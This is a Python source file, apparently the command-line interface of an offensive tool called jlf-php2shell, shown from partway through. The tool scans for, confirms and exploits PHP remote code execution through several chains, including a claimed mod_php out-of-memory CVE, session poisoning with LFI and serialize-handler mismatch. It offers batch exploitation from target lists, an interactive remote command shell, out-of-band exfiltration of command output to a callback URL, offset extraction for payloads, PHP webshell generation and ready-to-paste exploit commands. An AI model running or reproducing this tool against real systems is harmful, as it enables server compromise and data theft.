            "             Supports single -u, repeated -u, and -f target lists (IP:port and URLs mixed).\n"
            "  shell      Real RCE interactive jlf-rce> prompt OR scripted -c batch on ONE target URL (no persistent backdoor).\n"
            "  scan       Safe surface/version scan + endpoint discovery (no exploit unless --active-oom is passed).\n"
            "  confirm    Harmless PHP echo nonce proof (classic session poisoning + LFI; needs cleanup=Off; NOT the CVE).\n"
            "  offsets    Extract zval_ptr_dtor / zif_system offsets from libphp.so or debuginfod for custom profiles.\n"
            "  chains     Print built-in chain plugins JSON.   shell-gen   Generate a LOCAL password-protected PHP proof file only.\n"
            "\n"
            "QUICK COPY-PASTE (replace 192.168.1.50 with your target; --allow-private needed for private/loopback IPs)\n"
            "  python3 -m jlf_php2shell exploit -u http://192.168.1.50:8080/index.php --allow-private -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base http://192.168.1.50:8080/out\n"
            "  python3 -m jlf_php2shell shell -u http://192.168.1.50:8080/index.php --allow-private --proof-mode web --web-dir /var/www/html/out --fetch-base http://192.168.1.50:8080/out\n"
            "  python3 -m jlf_php2shell exploit -f targets.txt --allow-private -c 'id' --proof-mode oob --callback-url http://192.168.1.5/cb --json-out batch.json\n"
            "\n"
            "WHAT --proof-mode TO PICK (so you never guess)\n"
            "  auto (default) : web if --web-dir given; else oob on loopback target; else blind timing (NO stdout in blind!).\n"
            "  web            : best for Docker / remote HTTP targets with a writable web dir (auto rm -f + HTTP 404 recheck).\n"
            "  oob            : built-in local HTTP collector receives command stdout via curl POST; zero files on target.\n"
            "  blind          : multi-sample timing median ONLY -> status=LIKELY_EXECUTED, rce_confirmed=False (exit 1 by design); NO stdout.\n"
            "\n"
            + EXIT_CODE_TEXT +
            "\nFull manual: MANUAL.md in the repository root.\n"
        ))
    ap.add_argument("--version", action="version", version=f"jlf-php2shell {__version__}")
    sub = ap.add_subparsers(dest="cmd", required=True)

    s = sub.add_parser("scan", help="safe tiered vulnerability scan (NO exploit and NO OOM unless --active-oom)")
    s.add_argument("-u", "--url", dest="urls", action="append", default=None, help="target URL (repeatable)")
    s.add_argument("-f", "--file", dest="files", action="append", default=None, help="file with URLs ('-' for stdin)")
    s.add_argument("-p", "--path", dest="path_override", default=None, help="override endpoint path (e.g. /index.php)")
    s.add_argument("--threads", type=int, default=10, help="parallel scan threads (default: 10, max: 100)")
    s.add_argument("--delay", type=float, default=0.0, help="minimum delay between requests per thread (seconds)")
    s.add_argument("--session-marker-check", action="store_true",
                   help="optional Tier 3 session filename marker reflection check")
    s.add_argument("--no-discovery", action="store_true",
                   help="disable automatic endpoint and LFI candidate discovery (on by default in CLI scan)")
    s.add_argument("--discovery-max", type=int, default=30,
                   help="max candidate endpoints to probe per target in discovery (default: 30)")
    s.add_argument("--discovery-posts", type=int, default=8,
                   help="max endpoints to multipart-probe in discovery (default: 8)")
    s.add_argument("--active-oom", action="store_true",
                   help="enable active OOM differential probe (can crash PHP workers on unpatched systems)")
    s.add_argument("--oom-mb", type=int, default=2, help="OOM probe body size in MiB (1-32, default: 2)")
    s.add_argument("--resume", action="store_true", help="resume from SQLite cache (--db), skipping recently scanned non-error hosts")
    s.add_argument("--resume-max-age-hours", type=float, default=24.0, help="max age of cached results for --resume")
    s.add_argument("--save-db", action="store_true", help="persist scan results to --db SQLite database")
    s.add_argument("--quiet", action="store_true", help="only display VULNERABLE/LIKELY_VULNERABLE in human output")
    _add_network(s)
    _add_report(s)
    _add_consent_flag(s)

    c = sub.add_parser("confirm", help="harmless code-execution proof (PHP echo nonce only; no OS command, no OOM, no webshell)")
    c.add_argument("-u", "--url", dest="urls", action="append", default=None, help="target URL (repeatable)")
    c.add_argument("--lfi-url", dest="lfi_urls", action="append", default=None,
                   help="LFI template containing {path} or FUZZ, e.g. 'https://host/view.php?page={path}' (repeatable)")
    c.add_argument("--lfi-param", default=None, help="LFI query parameter name on target URL (e.g. page)")
    c.add_argument("--session-dir", dest="session_dirs", action="append", default=None,
                   help="remote session save_path directory (repeatable; prepended to defaults)")
    c.add_argument("--upload-url", dest="upload_urls", action="append", default=None,
                   help="preferred upload_progress writer endpoint URL(s) (auto-discovered if omitted)")
    c.add_argument("--max-templates", type=int, default=50, help="max LFI templates to test (default: 50)")
    c.add_argument("--no-discovery", action="store_true",
                   help="skip automatic endpoint/LFI discovery when --lfi-url/--lfi-param is not given")
    c.add_argument("--deadline", type=float, default=90.0, help="absolute per-target deadline seconds (default: 90)")
    c.add_argument("--max-requests", type=int, default=250, help="max requests per target including discovery (default: 250)")
    c.add_argument("--threads", type=int, default=1, help="concurrent targets (default: 1, max: 8)")
    _add_network(c)
    _add_report(c)
    _add_consent_flag(c)

    e = sub.add_parser("exploit", help="run REAL exploitation (default modphp-oom CVE RCE) with verified output and cleanup")
    e.add_argument("-u", "--url", dest="urls", action="append", default=None, help="target URL (repeatable)")
    e.add_argument("-f", "--file", dest="files", action="append", default=None, help="file with URLs ('-' for stdin)")
    e.add_argument("--chain", choices=["modphp-oom", "session-lfi", "handler-mismatch"], default="modphp-oom",
                   help="exploit chain (default: modphp-oom - real CVE-2026-109618/109619 OOM RCE on mod_php)")
    e.add_argument("-c", "--command", default="id", help="OS command to execute (default: id)")
    _add_modphp_oom_flags(e)
    e.add_argument("--lfi-url", dest="lfi_urls", action="append", default=None, help="LFI template with {path} or FUZZ")
    e.add_argument("--lfi-param", default=None, help="LFI query parameter name on target URL")
    e.add_argument("--session-dir", dest="session_dirs", action="append", default=None, help="session-lfi: extra session save_path dirs on target (repeatable)")
    e.add_argument("--max-templates", type=int, default=50, help="session-lfi: max LFI URL templates to try (default: 50)")
    e.add_argument("--no-discovery", action="store_true",
                   help="skip automatic endpoint/LFI discovery when --lfi-url/--lfi-param is not given")
    e.add_argument("--no-cleanup", action="store_true", help="skip automatic session-file self-unlink cleanup")
    e.add_argument("--gadget", default="", help="handler-mismatch: serialized POP gadget (supports {nonce} placeholder)")
    e.add_argument("--proof-url", default="", help="handler-mismatch: HTTP URL to verify marker")
    e.add_argument("--expect-marker", default="", help="handler-mismatch: expected proof marker (supports {nonce})")
    e.add_argument("--pollute-url", default="", help="handler-mismatch: endpoint that switches serialize_handler")
    e.add_argument("--upload-url", default="", help="preferred upload endpoint (session-lfi writer override / mismatch upload URL)")
    e.add_argument("--trigger-url", default="", help="handler-mismatch: session_start trigger endpoint override")
    e.add_argument("--pollute-attempts", type=int, default=10, help="handler-mismatch: max session pollution attempts (default: 10)")
    e.add_argument("--inject-attempts", type=int, default=20, help="session-lfi: max injection attempts per template (default: 20)")
    e.add_argument("--deadline", type=float, default=180.0, help="absolute per-target deadline seconds (default: 180)")
    e.add_argument("--max-requests", type=int, default=800, help="max requests per target including OOM probes (default: 800)")
    e.add_argument("--threads", type=int, default=1, help="concurrent targets (default: 1, max: 8)")
    _add_network(e)
    _add_report(e)
    _add_consent_flag(e)

    ch = sub.add_parser("chains", help="list built-in chain plugins and prerequisites")
    _add_consent_flag(ch)

    sg = sub.add_parser("shell-gen", help="generate a password-protected whitelisted local PHP proof file (NEVER uploads)")
    sg.add_argument("-o", "--out", required=True, help="output .php path on THIS machine")
    sg.add_argument("--password", default=None, help="password (>=8 chars). Omit to prompt hidden via getpass")
    sg.add_argument("--ttl-hours", type=float, default=24.0, help="server-side expiry hours (default: 24, max: 168)")
    sg.add_argument("--allow-command", action="append", default=None,
                    help="allowed command argv string (e.g. 'id' or 'uname -a'; no shell metachars; repeatable)")
    sg.add_argument("--author", default="jlf-php2shell", help="author name embedded in generated PHP comment (default: jlf-php2shell)")
    _add_consent_flag(sg)

    shp = sub.add_parser("shell", help="interactive or scripted real RCE shell via modphp-oom (no persistent backdoor)")
    shp.add_argument("-u", "--url", required=True, help="single target URL or IP:port (e.g. http://host:80/index.php or 10.0.0.5:80)")
    shp.add_argument("-c", "--command", action="append", default=None,
                     help="run this command non-interactively then exit (repeatable for a sequence); omit for interactive terminal")
    shp.add_argument("--json", action="store_true", help="print machine-readable JSON results (implies non-interactive single or batch)")
    _add_modphp_oom_flags(shp)
    _add_network(shp)
    _add_consent_flag(shp)

    ex = sub.add_parser("examples", help="print 40+ complete copy-paste scenario commands (no consent prompt)")
    _add_consent_flag(ex)
    ofp = sub.add_parser("offsets", help="extract libphp.so symbol offsets or emit custom modphp-oom profile JSON")
    ofg = ofp.add_mutually_exclusive_group(required=True)
    ofg.add_argument("--libphp", default=None, help="path to target libphp.so ELF file (local file or downloaded container binary)")
    ofg.add_argument("--build-id", default=None, help="GNU Build ID hex string to fetch unstripped debuginfo from debuginfod")
    ofp.add_argument("--debuginfod-url", default="https://debuginfod.debian.net",
                     help="debuginfod base URL for --build-id (default: https://debuginfod.debian.net)")
    ofp.add_argument("--emit-profile", default=None, metavar="PROFILE_NAME",
                     help="also emit a full modphp-oom profile JSON named PROFILE_NAME (symbol offsets filled; heap geometry defaults)")
    ofp.add_argument("--php-version", default="8.4.26", help="php_version label for --emit-profile (default: 8.4.26)")
    ofp.add_argument("--out", default=None, help="write resulting JSON to this file (0600 permissions)")
    _add_consent_flag(ofp)

    for act in ap._actions:
        if isinstance(act, argparse._SubParsersAction):
            for key, sp_obj in act.choices.items():
                sp_obj.formatter_class = argparse.RawDescriptionHelpFormatter
                if key in _SUB_EPILOGS:
                    sp_obj.epilog = _SUB_EPILOGS[key]
    return ap


def _cmd_scan(args: argparse.Namespace) -> int:
    urls = _collect_urls(args)
    scope = _resolve_scope(args)
    _precheck_scope(urls, scope, args.allow_private)
    headers = _parse_headers(args.header)
    if args.active_oom and not (1 <= args.oom_mb <= 32):
        raise ValueError("--oom-mb must be between 1 and 32")

    audit = AuditLogger(args.audit_log) if args.audit_log else None
    if args.active_oom:
        print("[!] Active OOM probe enabled - this may crash PHP workers on vulnerable systems.", file=sys.stderr)


    def _progress(done: int, total: int, r: dict) -> None:
        if not args.quiet and not args.json:
            if sys.stderr.isatty():
                print(f"\r[{done}/{total}] {r.get('cve_verdict'):16s} {r.get('target')[:60]:60s}", end="", file=sys.stderr, flush=True)
                if done == total:
                    print("", file=sys.stderr, flush=True)
            elif done == total or done % max(1, total // 20) == 0:
                print(f"[{done}/{total}] scanned...", file=sys.stderr, flush=True)

    results = scan_batch(
        urls, threads=args.threads, db_path=(args.db if (args.resume or args.save_db) else None),
        resume=args.resume, resume_max_age_hours=args.resume_max_age_hours,
        progress=_progress, timeout=args.timeout, allow_private=args.allow_private,
        scope=scope, active_oom=args.active_oom, oom_mb=args.oom_mb,
        session_marker_check=args.session_marker_check, path_override=args.path_override,
        discovery=not args.no_discovery, discovery_max=args.discovery_max,
        discovery_posts=args.discovery_posts,
        insecure=args.insecure, proxy=args.proxy,
        follow_redirects=args.follow_redirects, headers=headers,
        user_agent=args.user_agent, delay=args.delay, audit=audit)

    payload = {
        "tool": "jlf-php2shell", "version": __version__, "kind": "scan",
        "active_oom_enabled": args.active_oom,
        "summary": {
            "total": len(results),
            "vulnerable": sum(1 for r in results if r.get("cve_verdict") == "VULNERABLE"),
            "likely_vulnerable": sum(1 for r in results if r.get("cve_verdict") == "LIKELY_VULNERABLE"),
            "patched": sum(1 for r in results if r.get("cve_verdict") == "PATCHED"),
            "other": sum(1 for r in results if r.get("cve_verdict") not in ("VULNERABLE", "LIKELY_VULNERABLE", "PATCHED")),
        },
        "results": results,
    }
    emit_reports(args=args, payload=payload, kind="scan", title="jlf-php2shell Scan Report")
    if args.json:
        print(json.dumps(payload, indent=2, ensure_ascii=False))
    else:
        for r in results:
            if args.quiet and r.get("cve_verdict") not in ("VULNERABLE", "LIKELY_VULNERABLE"):
                continue
            print(f"[{r.get('cve_verdict'):16s}] conf={r.get('confidence'):6s} php={r.get('version') or 'hidden':10s} {r.get('target')}")
            for c in r.get("caveats") or []:
                print(f"    caveat: {c}")
            if r.get("error"):
                print(f"    error: {r['error']}")
            surf = r.get("attack_surface") or {}
            if surf:
                php_eps = surf.get("php_endpoints_found") or []
                lfi_cands = surf.get("lfi_candidates") or []
                print(f"    attack points: {len(php_eps)} PHP endpoints, {len(lfi_cands)} LFI candidate templates")
                for t in lfi_cands[:3]:
                    print(f"      LFI candidate: {t}")
            for cmd in (r.get("suggested_commands") or {}).get("confirm", [])[:1]:
                print(f"    next step (copy-paste): {cmd}")
        print(f"Summary: {json.dumps(payload['summary'])}")

    verdicts = {r.get("cve_verdict") for r in results}
    if verdicts & {"VULNERABLE", "LIKELY_VULNERABLE"}:
        return 0
    if verdicts and verdicts.issubset({"PATCHED", "NOT_APPLICABLE"}):
        return 1
    return 2


def _cmd_confirm(args: argparse.Namespace) -> int:
    urls = _collect_urls(args)
    scope = _resolve_scope(args)
    _precheck_scope(urls, scope, args.allow_private)
    audit = AuditLogger(args.audit_log) if args.audit_log else None
    headers = _parse_headers(args.header)
    run_id = __import__("uuid").uuid4().hex

    def _run_one(u: str) -> dict:
        return confirm_rce(
            u, lfi_urls=args.lfi_urls, lfi_param=args.lfi_param,
            session_dirs=args.session_dirs, max_templates=args.max_templates,
            upload_urls=args.upload_urls, auto_discover=not args.no_discovery,
            timeout=args.timeout, deadline_s=args.deadline, max_requests=args.max_requests,
            allow_private=args.allow_private, scope=scope, insecure=args.insecure,
            proxy=args.proxy, follow_redirects=args.follow_redirects, headers=headers,
            user_agent=args.user_agent, audit=audit, db_path=args.db, run_id=run_id)

    th = max(1, min(args.threads, 8))
    if th == 1 or len(urls) == 1:
        results = [_run_one(u) for u in urls]
    else:
        with cf.ThreadPoolExecutor(max_workers=th) as pool:
            results = list(pool.map(_run_one, urls))

    confirmed = sum(1 for r in results if r["rce_confirmed"])
    payload = {
        "tool": "jlf-php2shell", "version": __version__, "kind": "confirm",
        "run_id": run_id, "summary": {"total": len(results), "rce_confirmed": confirmed},
        "results": results,
    }
    emit_reports(args=args, payload=payload, kind="confirm", title="jlf-php2shell Proof-of-Execution Report")
    if args.json:
        print(json.dumps(payload, indent=2, ensure_ascii=False))
    else:
        for r in results:
            mark = "RCE_CONFIRMED" if r["rce_confirmed"] else "NOT_CONFIRMED"
            print(f"[{mark}] {r['target']} (attempts={r['attempts']}, requests={r['requests_made']})")
            if r["rce_confirmed"]:
                print(f"    proof: {r['proof']}")
            cl = r.get("cleanup") or {}
            print(f"    cleanup verified_removed={cl.get('verified_removed')} - {cl.get('note', '')}")
            if not r["rce_confirmed"]:
                print(f"    details: {r['details'][:300]}")
    return 0 if confirmed > 0 else 1


def _cmd_exploit(args: argparse.Namespace) -> int:
    urls = _collect_urls(args)
    scope = _resolve_scope(args)
    _precheck_scope(urls, scope, args.allow_private)
    audit = AuditLogger(args.audit_log) if args.audit_log else None
    headers = _parse_headers(args.header)

    if args.chain == "modphp-oom":
        ckwargs = _modphp_oom_kwargs(args)
    elif args.chain == "session-lfi":
        ckwargs = {"lfi_urls": args.lfi_urls, "lfi_param": args.lfi_param,
                   "session_dirs": args.session_dirs, "max_templates": args.max_templates,
                   "upload_urls": ([args.upload_url] if args.upload_url else None),
                   "auto_discover": not args.no_discovery}
    else:
        ckwargs = {"gadget": args.gadget, "proof_url": args.proof_url,
                   "expect_marker": args.expect_marker, "pollute_url": args.pollute_url,
                   "upload_url": args.upload_url, "trigger_url": args.trigger_url,
                   "pollute_attempts": args.pollute_attempts, "inject_attempts": args.inject_attempts}

    out = run_exploits(
        urls, chain_name=args.chain, command=args.command,
        timeout=args.timeout, deadline_s=args.deadline, max_requests=args.max_requests,
        threads=args.threads, auto_cleanup=not args.no_cleanup,
        allow_private=args.allow_private, scope=scope, insecure=args.insecure,
        proxy=args.proxy, follow_redirects=args.follow_redirects, headers=headers,
        user_agent=args.user_agent, db_path=args.db, audit=audit, chain_kwargs=ckwargs)

    emit_reports(args=args, payload=out, kind="exploit", title="jlf-php2shell Exploit Report")
    if args.json:
        print(json.dumps(out, indent=2, ensure_ascii=False))
    else:
        for r in out["results"]:
            print(f"[{r['status']}] {r['target']} rce_confirmed={r['rce_confirmed']} attempts={r['attempts']}")
            if r["proof"]:
                print(f"    output: {r['proof'][:500]}")
            cl = r.get("cleanup") or {}
            diag = r.get("diagnostics") or {}
            if diag.get("proof_method"):
                print(f"    chain={r.get('chain')} proof_method={diag.get('proof_method')}")
            print(f"    cleanup verified_removed={cl.get('verified_removed')} - {cl.get('note', '')}")
            if not r["rce_confirmed"]:
                print(f"    details: {r['details'][:300]}")
        print(f"Summary: {json.dumps(out['summary'])}")
    return 0 if out["summary"]["confirmed"] > 0 else 1


def _cmd_shell(args: argparse.Namespace) -> int:
    scope = _resolve_scope(args)
    client = HttpClient(
        timeout=max(15.0, args.timeout), insecure=args.insecure, scope=scope,
        allow_private=args.allow_private, user_agent=args.user_agent,
        budget={"count": 0}, max_requests=None,
    )
    sh: ModPhpOomShell | None = None
    exit_code = 1
    try:
        work_url, fb = select_working_url(client, args.url)
        if fb:
            print(f"[shell] scheme fallback selected: {work_url}", file=sys.stderr)
        ctx = ChainContext(client=client, timeout=max(15.0, args.timeout), deadline_s=0,
                           max_requests=0, run_id=__import__("uuid").uuid4().hex)
        sh = ModPhpOomShell(work_url, context=ctx, **_modphp_oom_kwargs(args))
        info = sh.open()
        if not info.get("opened"):
            print(f"[shell] Could not establish real RCE session: {info.get('details')}", file=sys.stderr)
            return 1
        print(f"[+] Real RCE session established (chain=modphp-oom, proof_mode={sh.proof_mode})", file=sys.stderr)
        print(f"    target={work_url} libphp_base={info.get('libphp_base')} zif_system={info.get('zif_system')} "
              f"leak_bytes={info.get('leak_decoded_bytes')}", file=sys.stderr)
        print("[+] No persistent webshell planted; output proof is verified per command. Type exit/quit to close.", file=sys.stderr)

        results: list[dict] = []
        unverified_cleanup: list[str] = []

        def _run_and_print(cmd: str) -> bool:
            r = sh.run(cmd)
            results.append(r)
            cl = r.get("cleanup") or {}
            if cl.get("verified_removed") is False:
                rf = cl.get("residual_file") or "unknown"
                unverified_cleanup.append(str(rf))
            if args.json:
                print(json.dumps(r, ensure_ascii=False))
            else:
                if r["rce_confirmed"]:
                    if r.get("proof"):
                        print(r["proof"])
                    elif r.get("mode") == "blind":
                        print("[blind timing confirmed - command output was NOT read back]")
                else:
                    print(f"[NOT_CONFIRMED] {r['details']}")
                if cl.get("verified_removed") is False:
                    print(f"[!] CLEANUP UNVERIFIED: residual file {cl.get('residual_file')}", file=sys.stderr)
            sys.stdout.flush()
            return bool(r["rce_confirmed"])

        if args.command or args.json:
            cmds = list(args.command or ["id"])
            all_ok = True
            for c in cmds:
                if not _run_and_print(c):
                    all_ok = False
            exit_code = 0 if (all_ok and not unverified_cleanup) else 1
        else:
            exit_code = 0
            while True:
                try:
                    line = input("jlf-rce> ")
                except EOFError:
                    print("", file=sys.stderr)
                    break
                except KeyboardInterrupt:
                    print("^C (type exit to close session)", file=sys.stderr)
                    continue
                s = line.strip()
                if not s:
                    continue
                if s.lower() in ("exit", "quit"):
                    break
                if s.lower() == "help":
                    print("Enter any shell command to execute on target via real zif_system RCE; 'exit' closes session.")
                    continue
                _run_and_print(s)
            if unverified_cleanup:
                exit_code = 1
                print(f"[!] {len(unverified_cleanup)} temporary proof file(s) could NOT be verified removed: "
                      + ", ".join(unverified_cleanup[:10]), file=sys.stderr)
        return exit_code
    finally:
        if sh is not None:
            sh.close()
        client.close()


def _cmd_offsets(args: argparse.Namespace) -> int:
    try:
        if args.libphp:
            info = extract_offsets_from_file(args.libphp)
        else:
            info = fetch_offsets_from_debuginfod(args.build_id, server=args.debuginfod_url)
        out_obj: dict
        if args.emit_profile:
            prof = build_custom_profile_json(
                name=args.emit_profile, php_version=args.php_version, lib_offsets=info)
            out_obj = prof
        else:
            out_obj = info
        text = json.dumps(out_obj, indent=2)
        if args.out:
            p = Path(args.out)
            p.write_text(text + "\n", encoding="utf-8")
            import os
            try:
                os.chmod(p, 0o600)
            except OSError:
                pass
            print(f"Saved JSON to {p}", file=sys.stderr)
        else:
            print(text)
        if args.emit_profile:
            print("Note: symbol offsets extracted; heap geometry fields (s_off/leak_spec) are defaults - verify on target build.",
                  file=sys.stderr)
        return 0
    except OffsetError as exc:
        print(f"[offsets error] {exc}", file=sys.stderr)
        return 2


def main(argv: list[str] | None = None) -> int:
    parser = _build_parser()
    args = parser.parse_args(argv)
    if getattr(args, "cmd", None) == "examples":
        print(EXAMPLES_TEXT)
        return 0
    try:
        # ONE-TIME startup consent. Nothing below this line ever prompts or checks tokens.
        ensure_consent(accept_terms=args.accept_terms)

        if args.cmd == "scan":
            return _cmd_scan(args)
        if args.cmd == "confirm":
            return _cmd_confirm(args)
        if args.cmd == "exploit":
            return _cmd_exploit(args)
        if args.cmd == "chains":
            print(json.dumps(list_chains(), indent=2, ensure_ascii=False))
            return 0
        if args.cmd == "shell":
            return _cmd_shell(args)
        if args.cmd == "offsets":
            return _cmd_offsets(args)
        if args.cmd == "shell-gen":
            import getpass
            pw = args.password
            if pw is None:
                pw = getpass.getpass("Shell password (min 8 chars): ")
                pw2 = getpass.getpass("Confirm password: ")
                if pw != pw2:
                    raise ValueError("Passwords do not match")
            info = generate_shell(args.out, password=pw, ttl_hours=args.ttl_hours,
                                  allow_commands=args.allow_command, author=args.author)
            print(json.dumps(info, indent=2, ensure_ascii=False))
            return 0
        parser.error(f"Unhandled command {args.cmd}")
        return 2
    except ConsentDeclined as exc:
        print(f"\n[Disclaimer not accepted - exit {consent.CONSENT_EXIT_CODE}] {exc}\n", file=sys.stderr)
        return consent.CONSENT_EXIT_CODE
    except PolicyError as exc:
        print(f"\n[Scope / network policy stopped run - exit 4] {exc}\n", file=sys.stderr)
        return 4
    except OffsetError as exc:
        print(f"[offsets error] {exc}", file=sys.stderr)
        return 2
    except ValueError as exc:
        print(f"[Input error] {exc}", file=sys.stderr)
        return 2
    except KeyboardInterrupt:
        print("\nInterrupted by operator.", file=sys.stderr)
        return 130
